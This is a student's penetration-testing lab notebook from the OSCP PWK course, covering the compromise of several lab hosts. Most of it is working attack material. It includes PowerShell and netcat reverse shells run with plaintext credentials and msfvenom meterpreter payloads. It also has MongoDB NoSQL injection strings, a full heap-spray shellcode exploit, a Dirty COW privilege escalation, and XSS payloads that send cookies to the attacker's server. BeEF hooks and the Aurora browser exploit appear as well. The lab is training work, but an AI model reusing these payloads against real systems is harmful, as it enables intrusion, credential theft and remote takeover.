# OSCP PWK Labs - pages 331-360 (10.11.0.162)

> Split from `A2.PWKLabs.pdf`
> Category: `labs`
> Pages: 331-360

## Page 331

The below code was used to use powershell as alice and run nc.exe with her priviledge rights and
get a shell back . I have tried to play with the filepath to get my shell working but failed.. I need to
investigate on it .

//NOTE: The use of any other port was blocked by the firewall so I had to use a allowed port 443

$username = 'alice'
$password = 'aliceishere'
$securePassword = ConvertTo-SecureString $password -AsPlainText -Force
$credential = New-Object System.Management.Automation.PSCredential
$username, $securePassword
Start-Process -FilePath C:\Users\Public\nc.exe -NoNewWindow -Credential
$credential -ArgumentList ("10.11.0.162","443","-e","cmd.exe") -
WorkingDirectory C:\Users\Public

## Page 332

//to run the script that I downloaded over from my Kali machine

powershell -ExecutionPolicy ByPass -command "& { . C:\Users\public\powershell.ps1; }"




Started a listener on my machine and got connection through my self


//so managed to login as Alice and got proof

## Page 333

//Failed commands to run



 C:\Windows\System32\runas.exe /env /noprofile /user:alice
"c:\users\public\nc.exe -nc 10.11.0.162 4444 -e cmd.exe"

## Page 334

//doesn't work

 C:\>psexec64 \\Bethany2 -u Test -p test -h "c:\users\public\nc.exe -nc
192.168.1.10 4444 -e cmd.exe"


//Creating powershell script

msfvenom -p windows/powershell_reverse_tcp LHOST=10.11.0.162 LPORT=448 -f raw > shell1.ps1

//Metasploit payload :
windows/powershell_reverse_tcp

//Executing the powershell

powershell -ExecutionPolicy Bypass -File shell1.ps1



TRYING WITH .EXE
//The use of .exe reverse shell to get a connection back
//Currently trying to execute a reverse shell ".exe " with powershell

//Created the meterpreter .exe and moved it across


msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.11.0.72 LPORT=443 -f exe > shell.exe

Copy \\10.11.0.72\ROPNOP\shell.exe

//Created a powershell.ps1 which contains how to execute shell.exe

$username = 'alice'
$password = 'aliceishere'
$securePassword = ConvertTo-SecureString $password -AsPlainText -Force
$credential = New-Object System.Management.Automation.PSCredential
$username, $securePassword
Start-Process -FilePath C:\Users\Public\shell.exe -NoNewWindow -Credential
$credential -WorkingDirectory C:\Users\Public
This part was changed to just include the path of the shell.exe
MAKE SURE THE LOCATION OF THE SHELL.EXE is the same as the script!!




//how to execute the powershell.ps1

## Page 335

powershell -ExecutionPolicy ByPass -command "& { . C:\Users\public\powershell.ps1; }"



We got a shell back and got the proof

## Page 336

NOTES:

Run the above as powershell.sp1
And run it with another



HUmble
25 April 2018
17:26


Remember of the nc –k command




Host is up, received arp-response (0.48s latency).
Not shown: 996 closed ports
Reason: 996 resets
PORT STATE SERVICE REASON             VERSION
22/tcp open ssh      syn-ack ttl 64 OpenSSH 6.0p1 Debian 4 (protocol 2.0)
80/tcp open http     syn-ack ttl 64 Apache httpd 2.2.22 ((Debian)) out of date
111/tcp open rpcbind syn-ack ttl 64 2-4 (RPC #100000)
443/tcp open ssl/http syn-ack ttl 64 Apache httpd 2.2.22 ((Debian))
MAC Address: 00:50:56:89:50:AC (VMware)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel


Look at the SSL of the apache :)

So saying the above has given me some cluses, the http://10.11.1.237/webdav requires
authentication , the password might be in the test file, the username is test.This can be our way into
the machine .

The way to connect to the webdav :
cadaver http://10.11.1.237/webdav


The use of the tool davtest scans for any open DAV

root@kali:/tmp# davtest -url http://10.11.1.237/webdav
********************************************************
Testing DAV connection
OPEN      FAIL: http://10.11.1.237/webdav Unauthorized. Basic realm="webdav"
root@kali:/tmp# davtest -url https://10.11.1.237/web1/web

## Page 337

********************************************************
Testing DAV connection
OPEN    FAIL: https://10.11.1.237/web1/web The URL "https://10.11.1.237/web1/web/" is not
DAV enabled or not accessible.
root@kali:/tmp# davtest -url https://10.11.1.237/web1
********************************************************
Testing DAV connection
OPEN     FAIL: https://10.11.1.237/web1 The URL "https://10.11.1.237/web1/" is not DAV
enabled or not accessible.
root@kali:/tmp# davtest -url https://10.11.1.237
********************************************************

Can we pass the password file to the authencation page ? We cannot crack it ..
The web1/passwd.dev

The http://10.11.1.237/webdev exist and requires login

Nxt : read about passing the hash of passwd.dav


The use of the took NOSQLMAP can be used by only if port 27017 is open which is currently not..



 Read this for cheat sheet injection
https://www.google.com/search?q=NoSQL+injection+cheat+sheet&client=firefox-b-
ab&source=lnms&tbm=isch&sa=X&ved=0ahUKEwiIi7T-
rtjaAhUKBsAKHdeGCfkQ_AUICigB&biw=1376&bih=691#imgrc=BJw4caBtjn8T_M:
dirb :

Found : /web1 (Status: 301)

https://10.11.1.237/web1/passwd.dav

test:$apr1$GDBY7mKy$otQYfmnQX8zRGXW96Y6ff0 -try to crack it




Found : /test (Status: 200) / https://10.11.1.237/cgi-bin/mongo/2.2.3/dbparse.py
a london garage DB

we crash it using ';#

using python 2.7.3 /usr/bin/python we have found an exploit for this :
exploit/linux/misc/mongod_native_helper but we need to open up the port 27017!

## Page 338

TRY TO OPEN THE PORT WHICH IS FILTER NOW

     pymongo exploit verion 2.2.3


     this is our exploit! look at nmap mongo
     mongodb-brute.nse
     mongodb-info.nse
     They all have to have port 27017 open try to open it

     read this and understand the mongo db :

     view-source:https://10.11.1.237/cgi-bin/mongo/2.2.3/dbparse.py

     Also look at the below stuff on how it works :

      https://www.exploit-db.com/exploits/24947/
 https://blog.rapid7.com/2016/07/28/pentesting-in-the-real-world-going-bananas-with-mongodb/
 https://blog.scrt.ch/2013/03/24/mongodb-0-day-ssji-to-rce/
 https://10.11.1.237/cgi-bin/mongo/2.2.3/dbparse.py
 https://www.youtube.com/watch?v=lcO1BTNh8r8
 https://security.stackexchange.com/questions/83231/mongodb-nosql-injection-in-python-
code?utm_medium=organic&utm_source=google_rich_qa&utm_campaign=google_rich_qa


"file:///usr/local/lib/python2.7/dist-packages/pymongo/helpers.py --->> python exploit



 ">/usr/local/lib/python2.7/dist-packages/pymongo/helpers.py</a> in
<strong>_unpack_response</strong>(response="<font
color="#c040c0">\x02\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x01\x00\
x00\x00</font>.<font color="#c040c0">\x00\x00\x00\x02</font>$err<font
color="#c040c0">\x00\x15\x00\x00\x00</font>$where compile error<font
color="#c040c0">\x00\x10</font>code<font color="#c040c0">\x00</font>V'<font
color="#c040c0">\x00\x00\x00</font>", cursor_id=None, as_class=&lt;type 'dict'&gt;,
tz_aware=False, uuid_subtype=3)</td></tr>
<tr><td><font
color="#909090"><tt>&nbsp;&nbsp;<small>&nbsp;&nbsp;&nbsp;97</small>&nbsp;&nbsp;&nbsp;&
nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;raise&nbsp;AutoReconnect(er
ror_object["$err"])<br>


//stuff about mongoDB

the default ports are 27017, 28017 , 27080

## Page 339

found : /manual (Status: 301)


found : /index (Status: 200)



Found : /index.html (Status: 200) waste of time

//nmap

leted NSE at 15:44, 1.31s elapsed
Initiating NSE at 15:44
Completed NSE at 15:44, 0.30s elapsed
Nmap scan report for 10.11.1.237
Host is up, received arp-response (0.15s latency).
Not shown: 65528 closed ports
Reason: 65528 resets
PORT STATE SERVICE REASON               VERSION
22/tcp open ssh syn-ack ttl 64 OpenSSH 6.0p1 Debian 4 (protocol 2.0)
80/tcp open http syn-ack ttl 64 Apache httpd 2.2.22 ((Debian))
111/tcp open rpcbind syn-ack ttl 64 2-4 (RPC #100000)
443/tcp open ssl/http syn-ack ttl 64 Apache httpd 2.2.22 ((Debian))
27017/tcp filtered mongod no-response
28017/tcp filtered mongod no-response
43890/tcp open status syn-ack ttl 64 1 (RPC #100024) ---->>> check this
MAC Address: 00:50:56:89:50:AC (VMware)


Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel




';alert("hell");CompanyName='




';sleep(50000);CompanyName='


';require('child_process').spawn('ls', ['-lh', '/usr']);CompanyName='

## Page 340

';return(true);var%20c='


';return(db.getCollectionNames().length == 1);var%20c='


return(db.getCollectionNames().length == 1)


var query= 'asdf';sleep(10);var c='asdf';


';return;C='




// has results
';return(true);CompanyName='
// has no results
';return(false);CompanyName='


// look for number of collections
';return(db.getCollectionNames().length > 1);CompanyName='
';return(db.getCollectionNames().length < 10);CompanyName='
';return(db.getCollectionNames().length < 5);CompanyName='
';return(db.getCollectionNames().length == 3);CompanyName='




// find length of each collection name
';return(db.getCollectionNames()[0].length ===3 );CompanyName='
';return(db.getCollectionNames()[1].length ===3 );CompanyName='


3 collections
* 7char name
* 14char name london_garages
* 13char name


// find name letter by letter
';return(db.getCollectionNames()[1][0] == 'a');CompanyName='

## Page 341

';return(db.getCollectionNames()[1][1] == 'a');CompanyName='
';return(db.getCollectionNames()[1][2] == 'a');CompanyName='




';alert("hell");CompanyName='




';sleep(50000);CompanyName='


';require('child_process').spawn('ls', ['-lh', '/usr']);CompanyName='




';return(true);var%20c='


';return(db.getCollectionNames().length == 1);var%20c='


return(db.getCollectionNames().length == 1)


var query= 'asdf';sleep(10);var c='asdf';


';return;C='




// has results
';return(true);'
// has no results
';return(false);'


// look for number of collections
';return(db.getCollectionNames().length > 1);'
';return(db.getCollectionNames().length < 10);'

## Page 342

';return(db.getCollectionNames().length < 5);'
';return(db.getCollectionNames().length == 3);'




// find length of each collection name
';return(db.getCollectionNames()[0].length ===3 );'
';return(db.getCollectionNames()[1].length ===3 );'


3 collections
* 7char name
* 14char name london_garages
* 13char name




';return(db.getCollectionNames()[1] === 'london_garages' );'


// find name letter by letter
';return(db.getCollectionNames()[0][0] == 'a');'
';return(db.getCollectionNames()[1][1] == 'a');'
';return(db.getCollectionNames()[1][2] == 'a');'


//so we know the that the collection database is test_database so we are looking for other ones




dbparse.py?Parm1='||(tojsononeline(db.system.find()[0])[0]=='u')|'




root@humble:/tmp/kernelpop-master# cd /root
lcd /root
root@humble:/root# s
ls
proof.txt
root@humble:/root# cat proof.txt
cat proof.txt
c3b6c8cfc0a9eb0905404b2f9a1468d9

## Page 343

root@humble:/root#




So we have found that thee is a vulnerability in the mongodb nosql form, the
vuln was in the $where clause statement . This was exploited by doing a nosql
injection . The vuln was exploited by simply doing an :


';sleep(50000);CompanyName='

So the search box we entered the above, this will separate from the next
command,
So next time try " '; "
So if it would work,
This link is perfect for explaining NOSQL injections in mongo DB :
 https://media.blackhat.com/bh-us-11/Sullivan/BH_US_11_Sullivan_Server_Side_WP.pdf
Read page 6




http://server/app.php?year=1995';while(1);var%20foo='bar



So in our case it was just the normal box we injected into but we started at the
highlighted bit

So then adding the above with the sleep for testing as noticed that the exploit
contained similar thing --> exploit : https://www.exploit-
db.com/exploits/24947/


So the blackhat paper states that you can ';while(1) which will halt the process


The exploit says to exploit into $where but we injected using while (1)
The below code is where we entered our generated shell code and pasted it in,
looking at the actual exploit we would see the space for putting our metasploit
code in .

## Page 344

We had to use a jse format which is produced like this :
For future any format of shellcode required you can specify it by:

 -f js_le   Change the js_le to anything you want it will format by it




';while(1){shellcode=unescape("%u0a6a%u315e%uf7db%u53e3%u5343%u026
a%u66b0%ue189%u80cd%u5b97%u0a68%u000b%u6848%u0002%ubb01%ue1
89%u666a%u5058%u5751%ue189%ucd43%u8580%u79c0%u4e19%u3d74%ua
268%u0000%u5800%u006a%u056a%ue389%uc931%u80cd%uc085%ubd79%u
27eb%u07b2%u00b9%u0010%u8900%uc1e3%u0ceb%ue3c1%ub00c%ucd7d%
u8580%u78c0%u5b10%ue189%ub699%ub00c%ucd03%u8580%u78c0%uff02%
ub8e1%u0001%u0000%u01bb%u0000%ucd00%u4180"); sizechunk=0x1000;
chunk=""; for(i=0;i<sizechunk;i++){ chunk+=unescape("%u9090%u9090"); }
chunk=chunk.substring(0,(sizechunk-shellcode.length)); testarray=new Array();
for(i=0;i<25000;i++){ testarray[i]=chunk+shellcode; }
ropchain=unescape("%uf768%u0816%u0c0c%u0c0c%u0000%u0c0c%u1000%u
0000%u0007%u0000%u0031%u0000%uffff%uffff%u0000%u0000");
sizechunk2=0x1000; chunk2=""; for(i=0;i<sizechunk2;i++){
chunk2+=unescape("%u5a70%u0805"); }
chunk2=chunk2.substring(0,(sizechunk2-ropchain.length)); testarray2=new
Array(); for(i=0;i<25000;i++){ testarray2[i]=chunk2+ropchain; }
nativeHelper.apply({"x" : 0x836e204},
["A"+"\x26\x18\x35\x08"+"MongoSploit!"+"\x58\x71\x45\x08"+"sthack is a
nice place to
be"+"\x6c\x5a\x05\x08"+"\x20\x20\x20\x20"+"\x58\x71\x45\x08"]);};var
foo='bar


After inserting the above code we ran out listener and we had a shell!

To get privilege escalation it was very easy I ran the below python on the
machine and it just told me which one and I picked the one that was
recommended. Very interesting that the package contained multiple kernel
exploits!
Also run the linux priv-sec checker :

wget http://10.11.0.72:8080/unix-privesc-check

## Page 345

https://github.com/spencerdodd/kernelpop
Downloaded it

wget http://10.11.0.72:8080/kernelpop-master.zip

It was vulnerable to dirty cow

//commands for kernal pop
python kernelpop.py -e CVE20165195_32

## Page 346

msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.11.0.72
LPORT=443 -f js_le
No platform was selected, choosing Msf::Module::Platform::Linux from the
payload
No Arch selected, selecting Arch: x86 from the payload
No encoder or badchars specified, outputting raw payload
Payload size: 123 bytes
Final size of js_le file: 372 bytes
%u0a6a%u315e%uf7db%u53e3%u5343%u026a%u66b0%ue189%u80cd%u5b9
7%u0a68%u000b%u6848%u0002%ubb01%ue189%u666a%u5058%u5751%ue1
89%ucd43%u8580%u79c0%u4e19%u3d74%ua268%u0000%u5800%u006a%u0
56a%ue389%uc931%u80cd%uc085%ubd79%u27eb%u07b2%u00b9%u0010%u
8900%uc1e3%u0ceb%ue3c1%ub00c%ucd7d%u8580%u78c0%u5b10%ue189%u
b699%ub00c%ucd03%u8580%u78c0%uff02%ub8e1%u0001%u0000%u01bb%u
0000%ucd00%u4180

## Page 347

jeff
01 May 2018
17:54




IP 10.11.1.223
Not shown: 987 closed ports
Reason: 987 resets
PORT      STATE SERVICE       REASON        VERSION
80/tcp open http         syn-ack ttl 128 Apache httpd 2.2.14 (DAV/2
mod_ssl/2.2.14 OpenSSL/0.9.8l mod_autoindex_color PHP/5.3.1 mod_apreq2-
20090110/2.7.1 mod_perl/2.0.4 Perl/v5.10.1)


135/tcp open msrpc            syn-ack ttl 128 Microsoft Windows RPC
139/tcp open netbios-ssn       syn-ack ttl 128 Microsoft Windows netbios-ssn
443/tcp open ssl/http     syn-ack ttl 128 Apache httpd 2.2.14 ((Win32)
DAV/2 mod_ssl/2.2.14 OpenSSL/0.9.8l
mod_autoindex_color PHP/5.3.1 mod_apreq2-20090110/2.7.1 mod_perl/2.0.4
Perl/v5.10.1)


445/tcp open microsoft-ds     syn-ack ttl 128 Microsoft Windows Server
2008 R2 microsoft-ds (workgroup: WORKGROUP)


3306/tcp open mysql?           syn-ack ttl 128
3389/tcp open ssl/ms-wbt-server? syn-ack ttl 128
49152/tcp open msrpc           syn-ack ttl 128 Microsoft Windows RPC
49153/tcp open msrpc           syn-ack ttl 128 Microsoft Windows RPC
49154/tcp open msrpc           syn-ack ttl 128 Microsoft Windows RPC
49155/tcp open msrpc           syn-ack ttl 128 Microsoft Windows RPC
49156/tcp open msrpc           syn-ack ttl 128 Microsoft Windows RPC

## Page 348

49157/tcp open msrpc               syn-ack ttl 128 Microsoft Windows RPC
MAC Address: 00:50:56:89:46:93 (VMware)
Service Info: Hosts: localhost, JEFF; OS: Windows; CPE:
cpe:/o:microsoft:windows, cpe:/o:microsoft:windows_server_2008:r2



//udp


PORT     STATE       SERVICE      VERSION
137/udp open           netbios-ns Microsoft Windows netbios-ns (workgroup:
WORKGROUP)
138/udp open|filtered netbios-dgm
500/udp open|filtered isakmp
4500/udp open|filtered nat-t-ike
5355/udp open|filtered llmnr
MAC Address: 00:50:56:89:46:93 (VMware)
Service Info: Host: JEFF; OS: Windows; CPE: cpe:/o:microsoft:windows




//Apache services might be XAMPP1.7.3


so the 443 just gives a xml error


the port 80 provides a login page and uses php PHP/5.3.1
flatfilelogin ?


There is a exploit for the flatfile :


https://10.11.1.223/flatfilelogin/userlist.txt

## Page 349

43cc1406555a57043b2730e6fda3a9e41 admin
5f4dcc3b5aa765d61d8327deb882cf99


43cc1406555a57043b2730e6fda3a9e41 admin
minus the 1
coffeelover



so i manage to login :



Niky: Hello, please leave me a message on this board. I monitor this page
frequently and will reply as soon as it is possible. Your messages will be deleted
from the board after I have viewed it and every time you log in (due to privacy
settings). Attention Jeff: I have changed my IP to 10.1.1.224 Thank you for the
suggestion.



****************************************
//the forum using shoutbox 1.0


//fails , only one vuln


http://www.example.com/shoutbox.php?root=http://www.example2.com?cm
d=id


http://www.example.com/shoutbox.php?root=http://10.11.0.72:8000


***********
the working vuln is :

## Page 350

'">><script>alert('XSS skh')</script>




a xss that gives shell


//so the arp request states that 251 is wanting to know the mac address of 224
so it can send messages
5434 262.687939579 Vmware_89:1f:3a Broadcast ARP 60 Who has
10.2.2.224? Tell 10.11.1.251




********attempt 1 to get shell***



<img src= x onerror=alert("xsspopup"!)> ---foucs




<img src="javascript:alert('xss');">

## Page 351

the alrt can be changed ro something else ?




<img src="http://10.11.0.72:8000">


<script src=http://10.11.0.72:8000/shell.jsp"></script>




************result ***********************
so the server does reach out to me !!!!


try different things using iframe src



<iframe SRC=<img src="http://10.11.0.162:8080/XYX5g3d" height = "110" width
="110"></iframe>


<img src="http://10.11.0.162:8000">


The above work, log :


10.11.1.251 - - [01/May/2018 16:39:33] "GET / HTTP/1.1" 200 -
10.11.1.251 - - [01/May/2018 16:41:44] "GET / HTTP/1.1" 200 -



********demo :


<img src="http://10.11.0.72:3000/hook.js">

## Page 352

http://10.11.0.72:3000/hook.js



//does reach out but very slow.. and doesnt run the jsp shell . try diff payload


<img src="http://10.11.0.72:8000/shell1.jsp">

http://10.11.0.162:8081/ehw0xjBCWq2pLv


<img src="http://10.11.0.162:8000">

<img src="http://10.11.0.1




http://10.11.0.162:8080/yjNvz8LdJwALEq
<img src="http://10.11.0.162:8080/yjNvz8LdJwALEq">
http://10.11.0.162:8080/SmtW8Yj


logs :


10.11.0.72 - - [01/May/2018 17:03:46] "GET /shell.jsp HTTP/1.1" 200 -


10.11.0.72 - - [01/May/2018 17:06:07] "GET / HTTP/1.1" 200 -


10.11.1.251 - - [01/May/2018 17:06:11] "GET /shell.jsp HTTP/1.1" 200 -
NICKY!



this will get the username and password in the cookies as a pop up .. so how
can i see that .. So the cookie does work


<img src="asdf" onerror="alert(document.cookie)"/>

## Page 353

try it :
<IMG
SRC="http://www.thesiteyouareon.com/somecommand.php?somevariables=
maliciouscode">



<IMG SRC="http://10.11.0.72:8000/somevariables=maliciouscode">


Charley Celice, [01.05.18 17:46]

document.write('<img src="http://10.11.0.162:8000/holla1.php?cookie=' + document.
document.write(<img src="http://10.11.0.162:8000/holla1.gif?cookie='+document.cookie+'"
/>')


document.write('<img src="http://10.11.0.162:8000/holla1.php?cookie=' +
document.cookie + ' " />')

<script> new image
().src="http://10.11.0.162:8000/holla1.php?"+document.cookie;</script>

Injecting javascript code in a page so when the navigator of another client
encounter it I they will be executed by the client. The


Javascript:img=new
Image();img.src="http://tools.lanmaster53.com/monster.php?cookie="+documen
t.cookie;

From <https://www.lanmaster53.com/2011/05/13/stealth-cookie-stealing-new-xss-technique/>




From <https://security.stackexchange.com/questions/49185/xss-cookie-stealing-without-redirecting-to-another-
page?utm_medium=organic&utm_source=google_rich_qa&utm_campaign=google_rich_qa>

## Page 354

Tried this last :


<script> document.location='http://10.11.0.162:8000/holla1.php?c='+document.cookie; </script>




It WORKED IT SHOWED MY COOKIE BUT NICKY HAS NO COOKIE TO SHOW

## Page 355

so basically it will reach out to my server and get the gif and it will display the
cookies in the logs,


try to get her to reach out to identify her browser so you can exploit t




works as well.


//sean keeps putting this script in and I have tried to ineject the same but
nothing is displayed changed the width and height to be bigger.
ng>sean:</strong>&nbsp;<iframe SRC="http://10.1.1.246/" height = "100"
width ="110"></iframe>
</p>


/




<iframe SRC="http://10.1.1.224/" height = "0" width ="0"></iframe>


<Img src = x onerror = "http://10.11.0.72:3000/hook.js: window.onerror =
alert; throw XSS">




//beef hook



<script type=text/javascript src=http://10.11.0.72:3000/hook.js ></script>

## Page 356

<script src="http://10.11.0.72:3000/hook.js"></script>


<SCRIPT SRC=http://10.11.0.72:3000/hook.js< B >



//to see if it touches our server


<script>window.location="http://10.11.0.72:8000"</script>



<html>


<head>


<iframe src="http://10.11.0.72:8000/php-reverse-shell.php ></iframe>
</head>


</html>



<iframe src="http://10.11.0.72:8000/php-reverse-shell.php ></iframe>


**************
The xammp has a /phpmyadmin page


so we know the application running is xampp which has mysql , php and ftp
and other services all in one, maybe look at xampp on linux ? to see how it is
installed.

## Page 357

****************


we need phpmyadmin bypass
there are multiple xampp exploits :


1) Title: XAMPP 3.2.1 & phpMyAdmin 4.1.6 <= multiple vulnerabilities
2) metasploit module webdav upload files :
/webdav/ check it out for other enumeration




demo for tomorrow : http://172.26.111.114/dvwa/index.php


nikto results :



a lot of false postivits


but the working ones :


/phpmyadmin/changelog.php



//logs that shows NICKYS machine.


127.0.0.1 - - [01/May/2018 15:35:57] "GET / HTTP/1.1" 200 -


ERROR:root:Host: 10.11.0.162:8000
User-Agent: Mozilla/5.0 (X11; Linux i686; rv:52.0) Gecko/20100101
Firefox/52.0

## Page 358

Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: http://10.11.1.223/flatfilelogin/shout.php
Connection: keep-alive


10.11.0.162 - - [01/May/2018 15:39:12] "GET / HTTP/1.1" 200 -

ERROR:root:Accept: */*
Referer: http://10.1.1.223/flatfilelogin/shout.php
Accept-Language: en-us
Accept-Encoding: gzip, deflate
User-Agent: Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1; SV1)
Host: 10.11.0.162:8000
Connection: Keep-Alive

10.11.1.251 - - [01/May/2018 15:40:12] "GET / HTTP/1.1" 200 -




[*] Server started.
[*] Gathering target information for 10.11.0.162
[*] Sending HTML response to 10.11.0.162
[*] Gathering target information for 10.11.1.251
[*] Sending HTML response to 10.11.1.251

<img src="http://10.11.0.162:8080/

<img src="http://10.11.0.162:8080/LJP1Cp">


<img src="http://10.11.0.162:8080/PTbdKK">


So after that trywindows/meterpreter/reverse_http

I did and it connects back like a charm without any issues , so port 80 is our
port to attack! But makde sure is fully encoded

## Page 359

http://10.11.0.162:80 handling request from 10.11.1.251; (UUID: cunb7ojs)
Unknown request to with UA 'Mozilla/4.0 (compatible; MSIE 6.0; Windows NT
5.1; SV1)'
[*] 10.11.1.251 ms10_002_aurora - Sending MS10-002 Microsoft Internet
Explorer "Aurora" Memory Corruption




Recent efforts


] Server started.
[*] Started bind handler
msf exploit(windows/browser/ms10_002_aurora) > [*] 10.11.0.162
ms10_002_aurora - Sending MS10-002 Microsoft Internet Explorer "Aurora"
Memory Corruption

msf exploit(windows/browser/ms10_002_aurora) >
[*] 10.11.1.251 ms10_002_aurora - Sending MS10-002 Microsoft Internet
Explorer "Aurora" Memory Corruption
[*] Started bind handler
[!] StageEncoder failed, falling back to no encoding
[*] Sending encoded stage (179779 bytes) to 10.11.1.251
[!] StageEncoder failed, falling back to no encoding
[*] Sending encoded stage (179779 bytes) to 10.11.0.162
[*] Meterpreter session 2 opened (10.11.0.162:35607 -> 10.11.0.162:22) at
2018-05-03 16:36:51 -0400

msf exploit(windows/browser/ms10_002_aurora) > sessions




<img src="http://10.11.0.162:800/MGlvTv4wsxm">

## Page 360

name = "10.11.0.162"
socket.gethostbyname(name)
http://10.11.0.162:8080/haYLklQN

this exploit :

(windows/browser/ms10_002_aurora)


msfvenom -p windows/shell_reverse_tcp LHOST=10.11.0.162 LPORT=22
EXITFUNC=process -b "\x00" -f js_le




%uf9bd%u4c45%udb8f%ud9c7%u2474%u5af4%uc931%u52b1%u6a31%u8312
%u04c2%u9303%uae4b%u9f7a%uacbc%u5f85%ud13d%uba0c%ud10c%ucf6b
%ue13f%u9df8%u8ab3%u35ad%ufe47%u3a79%ub5e0%u755f%ue6f1%u149c
%uf571%uf6f0%u3648%uf705%u2b8d%ua5e4%u2746%u595b%u7de2%ud260
%u90b8%u07e0%u9208%u96c1%ucd02%u19c1%u65c6%u0148%u430b%uba0
2%u3fff%u6a95%uc0ce%u533a%u32fe%u9442%uad39%uec31%u5039%u2b42
%u8e43%uafc7%u45e3%u0b7f%u8915%ud8e6%u6619%u866c%u793d%ubda1
%uf23a%u1144%u40cb%ub563%u1397%uec0a%uf57d%uee33%uaadd%u6591
%ubff3%u24ab%u0c9c%ud686%u1b5c%ua591%u846e%u2109%u4dc3%ub694
%u6424%u2860%u87db%u6191%ud318%u19c1%u5c89%ud98a%u8936%u891
d%u6298%u79de%ud359%u93b6%u0c56%u9ca6%u25bc%u674d%u4057%u67
99%u3c05%u679f%uab49%u8116%uc323%u1a7e%u7adc%ud0db%u827d%u9
df1%u08be%u62f6%uf970%u7073%u09e5%u2ace%u16a0%u42e4%u842e%u9
263%ub539%uc53b%u0b6e%u8332%u3282%ub1ec%ua25e%u71d7%u1785%u
78d9%u2348%u6afd%uac94%udeb9%ufb48%u8817%u552e%u62d6%u0af9%u
e2b0%u617c%u7403%uac81%u98f5%u1930%ua740%ucdfd%ud044%u6de3%u
0baa%u9ea0%u11e1%u3681%uc0ac%u5a93%u3f4f%u62d7%ub5cc%u90a8%u
bccc%uddad%u2d4a%u4edc%u513f%u6e73%u416a


//exploit

https://github.com/jivoi/pentest/blob/master/exploit_win/ms10-002-
aurora.py
